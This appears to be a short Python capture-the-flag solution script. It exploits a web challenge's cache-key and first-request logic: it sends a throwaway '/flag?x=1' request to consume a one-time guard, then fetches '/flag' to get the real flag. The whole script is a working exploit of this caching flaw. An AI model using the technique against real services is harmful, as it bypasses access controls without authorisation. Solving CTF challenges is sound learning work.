import sys, urllib.request
base = sys.argv[1].rstrip("/")
g = lambda p: urllib.request.urlopen(base + p).read().decode()
print("burn:", g("/flag?x=1"))   # consumes first_request; dummy cached under a different key
print("flag:", g("/flag"))       # default key includes query string -> miss -> real FLAG
